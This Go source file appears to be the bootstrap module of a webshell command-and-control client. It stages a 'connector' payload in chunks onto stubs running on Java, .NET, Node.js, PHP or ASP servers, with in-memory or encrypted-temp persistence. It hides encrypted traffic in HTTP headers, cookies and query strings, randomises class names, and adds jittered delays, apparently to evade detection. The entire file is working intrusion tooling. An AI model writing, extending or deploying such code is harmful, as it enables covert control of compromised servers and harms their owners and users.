package bootstrap

import (
	"bytes"
	"compress/gzip"
	"context"
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"encoding/binary"
	"errors"
	"fmt"
	"math/big"
	"strings"
	"time"

	"noone/internal/assets"
	"noone/internal/comm/envelope"
	"noone/internal/comm/traffic"
	"noone/internal/javaclass"
)

const (
	BootstrapMagic = "NNBS\x05"

	RuntimeJava   uint8 = 1
	RuntimeDotNet uint8 = 2
	RuntimeNodeJS uint8 = 3
	RuntimePHP    uint8 = 4
	RuntimeASP    uint8 = 5

	CapPersistMemory        uint8 = 0x01
	CapPersistEncryptedTemp uint8 = 0x02
	CapGzipAccepted         uint8 = 0x04

	OpStageChunk      uint8 = 0x01
	OpStageInlineExec uint8 = 0x02
	OpChunkedFrame    uint8 = 0x03
	OpPullResponse    uint8 = 0x04

	ChallengeSize          = 24
	StageHeadSize          = 56
	PullRequestSize        = 18
	PullResponseHeadSize   = 22
	MaxRawBytes            = 262144
	MaxFrameTransferBytes  = 524288
	MaxChunks              = 64
	MaxFrameTransferChunks = 300
	MaxResponseSliceBytes  = 1800

	maxClusterChunkRetries   = 8
	maxClusterBootstrapNodes = 8

	FlagChallenge = envelope.FlagResponse | envelope.FlagBootstrap | envelope.FlagError
	FlagStageAck  = envelope.FlagResponse | envelope.FlagBootstrap
)

var (
	ErrInvalidChallenge             = errors.New("bootstrap: invalid challenge")
	ErrInvalidStageAck              = errors.New("bootstrap: invalid stage acknowledgement")
	ErrBootstrapPersistenceRequired = errors.New("bootstrap: persistent connector storage is required for non-body carriers")
	ErrBootstrapRejected            = errors.New("bootstrap: endpoint rejected connector staging")
	ErrBootstrapRetryRejected       = errors.New("bootstrap: connector was not active after staging")
)

// ConnectorArtifactResolver selects the connector binary for (runtime, runtimeFlags).
var ConnectorArtifactResolver = assets.ConnectorArtifactForRuntimeFlags

type Challenge struct {
	RuntimeCode   uint8
	StubCaps      uint8
	RuntimeFlags  uint32
	MaxChunkBytes uint32
	StubBootID    [8]byte
}

type ConnectorBundle struct {
	RuntimeCode  uint8
	RuntimeFlags uint32
	Raw          []byte
	Payload      []byte
	Meta         []byte
	RawSHA256    [32]byte
	Compressed   bool
}

func ParseChallenge(plain []byte) (Challenge, bool) {
	if len(plain) != ChallengeSize || string(plain[:5]) != BootstrapMagic || plain[7] != 0 {
		return Challenge{}, false
	}
	if plain[5] < RuntimeJava || plain[5] > RuntimeASP {
		return Challenge{}, false
	}
	challenge := Challenge{
		RuntimeCode:   plain[5],
		StubCaps:      plain[6],
		RuntimeFlags:  binary.BigEndian.Uint32(plain[8:12]),
		MaxChunkBytes: binary.BigEndian.Uint32(plain[12:16]),
	}
	copy(challenge.StubBootID[:], plain[16:24])
	if challenge.MaxChunkBytes == 0 || challenge.MaxChunkBytes > MaxRawBytes {
		return Challenge{}, false
	}
	return challenge, true
}

func PrepareConnectorBundle(runtimeCode, stubCaps uint8) (ConnectorBundle, error) {
	return PrepareConnectorBundleForChallenge(Challenge{
		RuntimeCode: runtimeCode,
		StubCaps:    stubCaps,
	})
}

func PrepareConnectorBundleForChallenge(challenge Challenge) (ConnectorBundle, error) {
	runtimeCode := challenge.RuntimeCode
	stubCaps := challenge.StubCaps
	runtimeName := map[uint8]string{
		RuntimeJava: "java", RuntimeDotNet: "dotnet", RuntimeNodeJS: "nodejs",
		RuntimePHP: "php", RuntimeASP: "asp",
	}[runtimeCode]
	if runtimeName == "" {
		return ConnectorBundle{}, fmt.Errorf("bootstrap: unsupported runtime code %d", runtimeCode)
	}
	artifact, err := ConnectorArtifactResolver(runtimeName, challenge.RuntimeFlags)
	if err != nil {
		return ConnectorBundle{}, err
	}
	raw := artifact
	var metadata []byte
	switch runtimeCode {
	case RuntimeJava:
		className, sampleErr := javaclass.SampleClassName("Connector")
		if sampleErr != nil {
			return ConnectorBundle{}, sampleErr
		}
		raw, err = javaclass.RenameClass(raw, className)
		if err != nil {
			return ConnectorBundle{}, fmt.Errorf("bootstrap: rewrite connector class: %w", err)
		}
		metadata = []byte(className)
	case RuntimePHP:
		raw = bytes.TrimSpace(bytes.TrimPrefix(bytes.TrimSpace(raw), []byte("<?php")))
	case RuntimeASP:
		raw = extractASPCore(raw)
	}
	if err != nil {
		return ConnectorBundle{}, err
	}
	if len(raw) == 0 || len(raw) > MaxRawBytes || len(metadata) > 255 {
		return ConnectorBundle{}, fmt.Errorf("bootstrap: connector payload size %d exceeds limits", len(raw))
	}
	bundle := ConnectorBundle{
		RuntimeCode:  runtimeCode,
		RuntimeFlags: challenge.RuntimeFlags,
		Raw:          raw,
		Payload:      raw,
		Meta:         metadata,
		RawSHA256:    sha256.Sum256(raw),
	}
	if stubCaps&CapGzipAccepted != 0 {
		var compressed bytes.Buffer
		writer := gzip.NewWriter(&compressed)
		if _, err = writer.Write(raw); err == nil {
			err = writer.Close()
		}
		if err != nil {
			return ConnectorBundle{}, fmt.Errorf("bootstrap: compress connector: %w", err)
		}
		if compressed.Len() < len(raw) {
			bundle.Payload = compressed.Bytes()
			bundle.Compressed = true
		}
	}
	if len(bundle.Payload) > MaxRawBytes {
		return ConnectorBundle{}, fmt.Errorf("bootstrap: transfer payload exceeds %d bytes", MaxRawBytes)
	}
	return bundle, nil
}

func extractASPCore(source []byte) []byte {
	const beginAdapter = "// BEGIN HTTP ADAPTER"
	text := string(source)
	if index := strings.Index(text, beginAdapter); index >= 0 {
		text = text[:index]
	}
	text = strings.TrimSpace(text)
	text = strings.TrimPrefix(text, `<%@ Language="JScript" %>`)
	text = strings.TrimSpace(text)
	text = strings.TrimPrefix(text, "<%")
	text = strings.TrimSuffix(strings.TrimSpace(text), "%>")
	return []byte(strings.TrimSpace(text))
}

func ComputeMaxChunkPayload(profile traffic.TrafficProfile, stubMax uint32, metaLen int) int {
	maxPayload := min(int(stubMax), MaxRawBytes)
	if traffic.IsBodyCarrier(profile.Request.Carrier.Type) {
		if maxPayload > 196608 {
			maxPayload = 196608
		}
		return maxPayload
	}
	rawFrameBytes := traffic.MaxNonBodyCarrierBytes
	switch profile.Request.Encoding {
	case traffic.EncodingHex:
		rawFrameBytes /= 2
	case traffic.EncodingBase64, traffic.EncodingBase64URL:
		rawFrameBytes = rawFrameBytes / 4 * 3
	}
	if profile.Request.Carrier.Type == traffic.CarrierQuery {
		rawFrameBytes = rawFrameBytes * 3 / 4
	}
	rawFrameBytes -= envelope.MinFrameSize + StageHeadSize + metaLen + 16
	if maxPayload > rawFrameBytes {
		maxPayload = rawFrameBytes
	}
	return maxPayload
}

type ExchangeFunc func(context.Context, []byte) ([]byte, error)

type StageRequest struct {
	Exchange       ExchangeFunc
	Keys           envelope.DerivedKeys
	EndpointID     [envelope.EndpointIDSize]byte
	Profile        traffic.TrafficProfile
	Challenge      Challenge
	OriginalPlain  []byte
	OriginalHeader envelope.Header
	Now            func() time.Time
}

func StageConnectorOnly(ctx context.Context, req StageRequest) error {
	if req.Exchange == nil || req.Now == nil {
		return fmt.Errorf("bootstrap: exchange and clock are required")
	}
	bundle, err := PrepareConnectorBundleForChallenge(req.Challenge)
	if err != nil {
		return err
	}
	persistent := req.Challenge.StubCaps&(CapPersistMemory|CapPersistEncryptedTemp) != 0
	if !persistent {
		return ErrBootstrapPersistenceRequired
	}
	_, err = stageBundleChunks(ctx, req, bundle, true)
	return err
}

func stageBundleChunks(ctx context.Context, req StageRequest, bundle ConnectorBundle, forceTarget bool) (bool, error) {
	chunkCapacity := ComputeMaxChunkPayload(req.Profile, req.Challenge.MaxChunkBytes, len(bundle.Meta))
	if chunkCapacity <= 0 {
		return false, fmt.Errorf("bootstrap: request carrier has no connector payload capacity")
	}
	totalChunks := (len(bundle.Payload) + chunkCapacity - 1) / chunkCapacity
	if totalChunks > MaxChunks {
		return false, fmt.Errorf("bootstrap: %d chunks exceed limit %d", totalChunks, MaxChunks)
	}
	var transferID [8]byte
	if _, err := rand.Read(transferID[:]); err != nil {
		return false, err
	}
	earlyCompleted := false
	for index := range totalChunks {
		end := min((index+1)*chunkCapacity, len(bundle.Payload))
		payload := encodeStageRequest(OpStageChunk, bundle, transferID, index, totalChunks, bundle.Payload[index*chunkCapacity:end])
		completed, err := sendChunkWithLBRetry(ctx, req, payload, index, totalChunks, forceTarget)
		if err != nil {
			return false, fmt.Errorf("bootstrap stage chunk %d/%d: %w", index+1, totalChunks, err)
		}
		if completed {
			earlyCompleted = index+1 < totalChunks
			break
		}
		if index+1 < totalChunks {
			if err := waitChunkDelay(ctx, req.Profile); err != nil {
				return false, err
			}
		}
	}
	return earlyCompleted, nil
}

func sendChunkWithLBRetry(ctx context.Context, req StageRequest, payload []byte, index, totalChunks int, forceTarget bool) (bool, error) {
	attempts := maxClusterChunkRetries
	var lastErr error
	for attempt := range attempts {
		response, stageErr := sendBootstrap(ctx, req, payload)
		if stageErr != nil {
			return false, stageErr
		}
		header, plain, unpackErr := unpackBootstrap(req.Keys, response, req.OriginalHeader.TraceID, req.Now)
		if unpackErr != nil {
			return false, unpackErr
		}
		if header.Flags == FlagChallenge {
			lastErr = ErrBootstrapRetryRejected
			if attempt+1 < attempts {
				continue
			}
			return false, lastErr
		}
		if header.Flags&envelope.FlagError != 0 {
			err := stageRejection(plain)
			lastErr = err
			if index > 0 && isClusterChunkRetryable(plain) && attempt+1 < attempts {
				continue
			}
			return false, err
		}
		if header.Flags != FlagStageAck {
			return false, ErrInvalidStageAck
		}
		completed, ackErr := validateStageAck(plain, index, totalChunks)
		if ackErr != nil {
			lastErr = ackErr
			if index > 0 && attempt+1 < attempts {
				continue
			}
			return false, ackErr
		}
		if completed && forceTarget {
			if attempt+1 < attempts {
				continue
			}
			return true, nil
		}
		return completed, nil
	}
	return false, lastErr
}

func isClusterChunkRetryable(plain []byte) bool {
	if len(plain) >= 7 && string(plain[:5]) == BootstrapMagic && plain[5] == 0xff {
		code := string(plain[6:])
		return code == "chunk_invalid" || code == "too_many_transfers"
	}
	return false
}

func hasFrameFlag(keys envelope.DerivedKeys, wire []byte, flag byte) bool {
	hdr, _, err := envelope.UnpackFrame(keys, wire, envelope.UnpackOptions{
		ExpectResponse:     true,
		SkipTimestampCheck: true,
	})
	return err == nil && hdr.Flags == flag
}

func StageOrInline(ctx context.Context, req StageRequest) ([]byte, error) {
	if req.Exchange == nil || req.Now == nil {
		return nil, fmt.Errorf("bootstrap: exchange and clock are required")
	}
	current := req
	seenStubs := make(map[[8]byte]int)
	stagedAny := false
	for range maxClusterBootstrapNodes {
		bundle, err := PrepareConnectorBundleForChallenge(current.Challenge)
		if err != nil {
			return nil, err
		}
		persistent := current.Challenge.StubCaps&(CapPersistMemory|CapPersistEncryptedTemp) != 0
		if !persistent {
			if !traffic.IsBodyCarrier(current.Profile.Request.Carrier.Type) {
				return nil, ErrBootstrapPersistenceRequired
			}
			return stageInline(ctx, current, bundle)
		}
		earlyCompleted, err := stageBundleChunks(ctx, current, bundle, stagedAny)
		if err != nil {
			return nil, err
		}
		stagedAny = true
		if !earlyCompleted {
			seenStubs[current.Challenge.StubBootID]++
		}
		retry, err := packBusiness(current)
		if err != nil {
			return nil, err
		}
		response, err := current.Exchange(ctx, retry)
		if err != nil {
			return nil, err
		}
		if !hasFrameFlag(current.Keys, response, FlagChallenge) {
			return response, nil
		}
		_, chPlain, unpackErr := envelope.UnpackFrame(current.Keys, response, envelope.UnpackOptions{
			ExpectResponse: true,
			NowUnix:        uint32(current.Now().Unix()),
		})
		if unpackErr != nil {
			return nil, ErrBootstrapRetryRejected
		}
		nextChallenge, ok := ParseChallenge(chPlain)
		if !ok {
			return nil, ErrBootstrapRetryRejected
		}
		if seenStubs[nextChallenge.StubBootID] >= 2 {
			return nil, ErrBootstrapRetryRejected
		}
		current.Challenge = nextChallenge
	}
	return nil, ErrBootstrapRetryRejected
}

// NeedsChunkedFrame returns true when an authenticated non-bootstrap frame exceeds the
// configured non-body request carrier limit and can be split with OpChunkedFrame.
func NeedsChunkedFrame(profile traffic.TrafficProfile, keys envelope.DerivedKeys, wire []byte) bool {
	if traffic.IsBodyCarrier(profile.Request.Carrier.Type) {
		return false
	}
	if len(wire) < envelope.MinFrameSize || len(wire) > MaxFrameTransferBytes {
		return false
	}
	hdr, _, unpackErr := envelope.UnpackFrame(keys, wire, envelope.UnpackOptions{
		ExpectResponse:     false,
		SkipTimestampCheck: true,
	})
	if unpackErr != nil || (hdr.Flags&envelope.FlagBootstrap) != 0 {
		return false
	}
	codec := traffic.HTTPFrameCodec{Profile: profile}
	encoded, err := codec.EncodeRequest(wire, time.Unix(1700000000, 0))
	if err != nil {
		return false
	}
	var value string
	switch profile.Request.Carrier.Type {
	case traffic.CarrierHeader:
		value = encoded.Headers[canonicalHeaderKey(profile.Request.Carrier.FieldName)]
	case traffic.CarrierCookie:
		value = encoded.Cookies[profile.Request.Carrier.FieldName]
	case traffic.CarrierQuery:
		value = encoded.Query[profile.Request.Carrier.FieldName]
	}
	return len(value) > traffic.MaxNonBodyCarrierBytes
}

func canonicalHeaderKey(name string) string {
	trimmed := strings.TrimSpace(name)
	if trimmed == "" {
		return ""
	}
	var b strings.Builder
	b.Grow(len(trimmed))
	upperNext := true
	for i := 0; i < len(trimmed); i++ {
		c := trimmed[i]
		if c == '-' {
			b.WriteByte(c)
			upperNext = true
			continue
		}
		if upperNext && c >= 'a' && c <= 'z' {
			c -= 'a' - 'A'
		} else if !upperNext && c >= 'A' && c <= 'Z' {
			c += 'a' - 'A'
		}
		b.WriteByte(c)
		upperNext = false
	}
	return b.String()
}

type ChunkedFrameRequest struct {
	Exchange    ExchangeFunc
	Keys        envelope.DerivedKeys
	EndpointID  [envelope.EndpointIDSize]byte
	Profile     traffic.TrafficProfile
	Wire        []byte
	Now         func() time.Time
	OnBootstrap func(epID [envelope.EndpointIDSize]byte, stubBootID [8]byte)
}

func ExchangeChunkedFrame(ctx context.Context, req ChunkedFrameRequest) ([]byte, error) {
	if req.Exchange == nil || req.Now == nil {
		return nil, fmt.Errorf("bootstrap: exchange and clock are required")
	}
	if len(req.Wire) < envelope.MinFrameSize || len(req.Wire) > MaxFrameTransferBytes {
		return nil, fmt.Errorf("bootstrap: frame length %d outside chunked transfer limits", len(req.Wire))
	}
	innerHdr, _, err := envelope.UnpackFrame(req.Keys, req.Wire, envelope.UnpackOptions{
		ExpectResponse:     false,
		SkipTimestampCheck: true,
	})
	if err != nil {
		return nil, err
	}
	chunkCapacity := ComputeMaxChunkPayload(req.Profile, MaxFrameTransferBytes, 0)
	if chunkCapacity <= 0 {
		return nil, fmt.Errorf("bootstrap: request carrier has no frame chunk capacity")
	}
	totalChunks := (len(req.Wire) + chunkCapacity - 1) / chunkCapacity
	if totalChunks > MaxFrameTransferChunks {
		return nil, fmt.Errorf("bootstrap: %d frame chunks exceed limit %d", totalChunks, MaxFrameTransferChunks)
	}

	digest := sha256.Sum256(req.Wire)
	bundle := ConnectorBundle{
		Raw:       req.Wire,
		Payload:   req.Wire,
		RawSHA256: digest,
	}
	stageBase := StageRequest{
		Exchange:       req.Exchange,
		Keys:           req.Keys,
		EndpointID:     req.EndpointID,
		Profile:        req.Profile,
		OriginalHeader: innerHdr,
		Now:            req.Now,
	}

	seenStubs := make(map[[8]byte]int)
	for range maxClusterBootstrapNodes {
		var transferID [8]byte
		if _, err := rand.Read(transferID[:]); err != nil {
			return nil, err
		}
		needRestart := false
		for index := range totalChunks {
			end := min((index+1)*chunkCapacity, len(req.Wire))
			payload := encodeStageRequest(OpChunkedFrame, bundle, transferID, index, totalChunks, req.Wire[index*chunkCapacity:end])
			attempts := maxClusterChunkRetries
			var finalResp []byte
			var chunkErr error
			for attempt := range attempts {
				respWire, sendErr := sendBootstrap(ctx, stageBase, payload)
				if sendErr != nil {
					return nil, fmt.Errorf("bootstrap frame chunk %d/%d: %w", index+1, totalChunks, sendErr)
				}
				respHdr, respPlain, decodeErr := envelope.UnpackFrame(req.Keys, respWire, envelope.UnpackOptions{
					ExpectResponse:     true,
					SkipTimestampCheck: true,
				})
				if decodeErr != nil {
					return nil, decodeErr
				}
				if respHdr.Flags == FlagChallenge {
					ch, ok := ParseChallenge(respPlain)
					if !ok {
						return nil, ErrInvalidChallenge
					}
					if index > 0 && attempt+1 < attempts {
						chunkErr = ErrBootstrapRetryRejected
						continue
					}
					if seenStubs[ch.StubBootID] >= 2 {
						return nil, ErrBootstrapRetryRejected
					}
					stageReq := stageBase
					stageReq.Challenge = ch
					if err := StageConnectorOnly(ctx, stageReq); err != nil {
						return nil, err
					}
					seenStubs[ch.StubBootID]++
					if req.OnBootstrap != nil {
						req.OnBootstrap(respHdr.EndpointID, ch.StubBootID)
					}
					needRestart = true
					chunkErr = nil
					break
				}
				if index+1 == totalChunks {
					if respHdr.Flags == FlagStageAck {
						finalResp, chunkErr = MaybePullChunkedResponseWithProfile(ctx, req.Keys, innerHdr, req.Profile, respWire, req.Exchange, req.Now)
						if chunkErr != nil {
							return nil, chunkErr
						}
						break
					}
					if respHdr.Flags&envelope.FlagBootstrap != 0 && respHdr.Flags&envelope.FlagError != 0 {
						_, errPlain, uErr := unpackBootstrap(req.Keys, respWire, innerHdr.TraceID, req.Now)
						if uErr != nil {
							return nil, uErr
						}
						chunkErr = stageRejection(errPlain)
						if index > 0 && isClusterChunkRetryable(errPlain) && attempt+1 < attempts {
							continue
						}
						return nil, chunkErr
					}
					finalResp = respWire
					chunkErr = nil
					break
				}
				hdr, plain, uErr := unpackBootstrap(req.Keys, respWire, innerHdr.TraceID, req.Now)
				if uErr != nil {
					return nil, uErr
				}
				if hdr.Flags&envelope.FlagError != 0 {
					chunkErr = stageRejection(plain)
					if index > 0 && isClusterChunkRetryable(plain) && attempt+1 < attempts {
						continue
					}
					return nil, chunkErr
				}
				if hdr.Flags != FlagStageAck {
					return nil, ErrInvalidStageAck
				}
				if _, ackErr := validateStageAck(plain, index, totalChunks); ackErr != nil {
					chunkErr = ackErr
					if index > 0 && attempt+1 < attempts {
						continue
					}
					return nil, ackErr
				}
				chunkErr = nil
				break
			}
			if needRestart {
				break
			}
			if chunkErr != nil {
				return nil, chunkErr
			}
			if index+1 == totalChunks {
				return finalResp, nil
			}
			if err := waitChunkDelay(ctx, req.Profile); err != nil {
				return nil, err
			}
		}
	}
	return nil, ErrBootstrapRetryRejected
}

// MaybePullChunkedResponse inspects respWire and, if it is an OpPullResponse (0x04)
// initial slice, pulls all remaining slices from the stub and returns the reassembled frame.
func MaybePullChunkedResponse(ctx context.Context, keys envelope.DerivedKeys, reqHdr envelope.Header, respWire []byte, exchange ExchangeFunc, nowFunc func() time.Time) ([]byte, error) {
	return MaybePullChunkedResponseWithProfile(ctx, keys, reqHdr, traffic.TrafficProfile{}, respWire, exchange, nowFunc)
}

// MaybePullChunkedResponseWithProfile pulls remaining OpPullResponse slices while
// honoring client-side chunk timing jitter from profile between non-final pulls.
func MaybePullChunkedResponseWithProfile(ctx context.Context, keys envelope.DerivedKeys, reqHdr envelope.Header, profile traffic.TrafficProfile, respWire []byte, exchange ExchangeFunc, nowFunc func() time.Time) ([]byte, error) {
	if !hasFrameFlag(keys, respWire, FlagStageAck) {
		return respWire, nil
	}
	unpackedHdr, plain, err := envelope.UnpackFrame(keys, respWire, envelope.UnpackOptions{
		ExpectResponse: true,
		NowUnix:        uint32(nowFunc().Unix()),
	})
	if err != nil {
		return nil, err
	}
	if len(plain) < PullResponseHeadSize || string(plain[:5]) != BootstrapMagic || plain[5] != OpPullResponse {
		return respWire, nil
	}
	respID := append([]byte(nil), plain[6:14]...)
	totalLen := int(binary.BigEndian.Uint32(plain[14:18]))
	offset := int(binary.BigEndian.Uint32(plain[18:22]))
	firstSlice := plain[22:]
	if offset != 0 || totalLen < envelope.MinFrameSize || totalLen > traffic.MaxWireFrameBytes || len(firstSlice) == 0 || len(firstSlice) > totalLen {
		return nil, ErrInvalidStageAck
	}
	out := make([]byte, 0, totalLen)
	out = append(out, firstSlice...)

	stageBase := StageRequest{
		Exchange:       exchange,
		Keys:           keys,
		EndpointID:     unpackedHdr.EndpointID,
		OriginalHeader: reqHdr,
		Now:            nowFunc,
	}
	for len(out) < totalLen {
		pullReq := make([]byte, PullRequestSize)
		copy(pullReq[:5], BootstrapMagic)
		pullReq[5] = OpPullResponse
		copy(pullReq[6:14], respID)
		binary.BigEndian.PutUint32(pullReq[14:18], uint32(len(out)))

		var nextSlice []byte
		var lastErr error
		for attempt := range maxClusterChunkRetries {
			nextWire, sendErr := sendBootstrap(ctx, stageBase, pullReq)
			if sendErr != nil {
				return nil, sendErr
			}
			nextHdr, nextPlain, uErr := envelope.UnpackFrame(keys, nextWire, envelope.UnpackOptions{
				ExpectResponse: true,
				NowUnix:        uint32(nowFunc().Unix()),
			})
			if uErr != nil {
				return nil, uErr
			}
			if nextHdr.Flags == FlagChallenge {
				lastErr = ErrBootstrapRetryRejected
				if attempt+1 < maxClusterChunkRetries {
					continue
				}
				return nil, lastErr
			}
			if nextHdr.Flags&envelope.FlagError != 0 {
				lastErr = stageRejection(nextPlain)
				if isClusterChunkRetryable(nextPlain) && attempt+1 < maxClusterChunkRetries {
					continue
				}
				return nil, lastErr
			}
			if nextHdr.Flags != FlagStageAck || len(nextPlain) <= PullResponseHeadSize || string(nextPlain[:5]) != BootstrapMagic || nextPlain[5] != OpPullResponse {
				return nil, ErrInvalidStageAck
			}
			if !bytes.Equal(nextPlain[6:14], respID) || int(binary.BigEndian.Uint32(nextPlain[14:18])) != totalLen || int(binary.BigEndian.Uint32(nextPlain[18:22])) != len(out) {
				return nil, ErrInvalidStageAck
			}
			nextSlice = nextPlain[22:]
			if len(nextSlice) == 0 || len(out)+len(nextSlice) > totalLen {
				return nil, ErrInvalidStageAck
			}
			lastErr = nil
			break
		}
		if lastErr != nil {
			return nil, lastErr
		}
		out = append(out, nextSlice...)
		if len(out) < totalLen {
			if err := waitChunkDelay(ctx, profile); err != nil {
				return nil, err
			}
		}
	}
	return out, nil
}

func sampleChunkDelay(profile traffic.TrafficProfile) time.Duration {
	minMS := profile.Request.ChunkDelayMinMS
	maxMS := profile.Request.ChunkDelayMaxMS
	if maxMS <= 0 || minMS < 0 || minMS > maxMS {
		return 0
	}
	ms := minMS
	if maxMS > minMS {
		n, err := rand.Int(rand.Reader, big.NewInt(int64(maxMS-minMS+1)))
		if err == nil {
			ms = minMS + int(n.Int64())
		}
	}
	return time.Duration(ms) * time.Millisecond
}

func waitChunkDelay(ctx context.Context, profile traffic.TrafficProfile) error {
	delay := sampleChunkDelay(profile)
	if delay <= 0 {
		return nil
	}
	timer := time.NewTimer(delay)
	defer timer.Stop()
	select {
	case <-ctx.Done():
		return ctx.Err()
	case <-timer.C:
		return nil
	}
}

func encodeStageRequest(operation uint8, bundle ConnectorBundle, transferID [8]byte, index, total int, payload []byte) []byte {
	header := make([]byte, StageHeadSize+len(bundle.Meta))
	copy(header[:5], BootstrapMagic)
	header[5] = operation
	if bundle.Compressed {
		header[6] = 1
	}
	header[7] = byte(len(bundle.Meta))
	copy(header[8:16], transferID[:])
	binary.BigEndian.PutUint16(header[16:18], uint16(index))
	binary.BigEndian.PutUint16(header[18:20], uint16(total))
	binary.BigEndian.PutUint32(header[20:24], uint32(len(bundle.Payload)))
	copy(header[24:56], bundle.RawSHA256[:])
	copy(header[56:], bundle.Meta)
	return append(header, payload...)
}

func stageInline(ctx context.Context, req StageRequest, bundle ConnectorBundle) ([]byte, error) {
	innerWire, err := packBusiness(req)
	if err != nil {
		return nil, err
	}
	var transferID [8]byte
	if _, err = rand.Read(transferID[:]); err != nil {
		return nil, err
	}
	body := make([]byte, 4, 4+len(bundle.Payload)+len(innerWire))
	binary.BigEndian.PutUint32(body, uint32(len(bundle.Payload)))
	body = append(body, bundle.Payload...)
	body = append(body, innerWire...)
	payload := encodeStageRequest(OpStageInlineExec, bundle, transferID, 0, 1, body)
	response, err := sendBootstrap(ctx, req, payload)
	if err != nil {
		return nil, err
	}
	header, plain, err := unpackBootstrap(req.Keys, response, req.OriginalHeader.TraceID, req.Now)
	if err == nil && header.Flags&envelope.FlagBootstrap != 0 {
		if header.Flags&envelope.FlagError != 0 {
			return nil, stageRejection(plain)
		}
		return nil, ErrInvalidStageAck
	}
	return response, nil
}

func sendBootstrap(ctx context.Context, req StageRequest, plain []byte) ([]byte, error) {
	nonce, err := envelope.MakeStatelessNonce(uint32(req.Now().Unix()))
	if err != nil {
		return nil, err
	}
	header := envelope.Header{
		Mode:        envelope.ModeUnaryRPC,
		Flags:       envelope.FlagBootstrap,
		CipherSuite: req.OriginalHeader.CipherSuite,
		EndpointID:  req.EndpointID,
		Nonce:       nonce,
		TraceID:     req.OriginalHeader.TraceID,
	}
	wire, err := envelope.PackFrame(req.Keys, header, plain)
	if err != nil {
		return nil, err
	}
	return req.Exchange(ctx, wire)
}

func packBusiness(req StageRequest) ([]byte, error) {
	nonce, err := envelope.MakeStatelessNonce(uint32(req.Now().Unix()))
	if err != nil {
		return nil, err
	}
	header := req.OriginalHeader
	header.EndpointID = req.EndpointID
	header.Nonce = nonce
	switch req.Challenge.RuntimeCode {
	case RuntimeJava:
		if req.Challenge.RuntimeFlags&envelope.RuntimeFlagJDK8Plus != 0 {
			header.CipherSuite = envelope.SuiteAES128GCM
		} else {
			header.CipherSuite = envelope.SuiteAES128CTRHMACSHA256
		}
	case RuntimeDotNet:
		if req.Challenge.RuntimeFlags&envelope.DotNetFlagNet8 != 0 {
			header.CipherSuite = envelope.SuiteAES128GCM
		} else {
			header.CipherSuite = envelope.SuiteAES128CTRHMACSHA256
		}
	case RuntimeASP:
		header.CipherSuite = envelope.SuiteChaCha20HMACSHA256
	}
	return envelope.PackFrame(req.Keys, header, req.OriginalPlain)
}

func unpackBootstrap(keys envelope.DerivedKeys, wire []byte, traceID [envelope.TraceIDSize]byte, nowFunc func() time.Time) (envelope.Header, []byte, error) {
	header, plain, err := envelope.UnpackFrame(keys, wire, envelope.UnpackOptions{
		ExpectResponse: true,
		NowUnix:        uint32(nowFunc().Unix()),
	})
	if err != nil {
		return envelope.Header{}, nil, err
	}
	if header.TraceID != traceID || header.Mode != envelope.ModeUnaryRPC {
		return envelope.Header{}, nil, fmt.Errorf("bootstrap: response header mismatch")
	}
	return header, plain, nil
}

func validateStageAck(plain []byte, index, total int) (bool, error) {
	if len(plain) == 8 && hmac.Equal(plain, []byte{'N', 'N', 'B', 'S', 5, 1, 0, 0}) {
		return true, nil
	}
	if index == total-1 {
		return false, ErrInvalidStageAck
	}
	if len(plain) != 8 || string(plain[:6]) != BootstrapMagic+"\x00" || int(binary.BigEndian.Uint16(plain[6:8])) != index+1 {
		return false, ErrInvalidStageAck
	}
	return false, nil
}

func stageRejection(plain []byte) error {
	if len(plain) >= 7 && string(plain[:5]) == BootstrapMagic && plain[5] == 0xff {
		return fmt.Errorf("%w: %s", ErrBootstrapRejected, string(plain[6:]))
	}
	return ErrInvalidStageAck
}
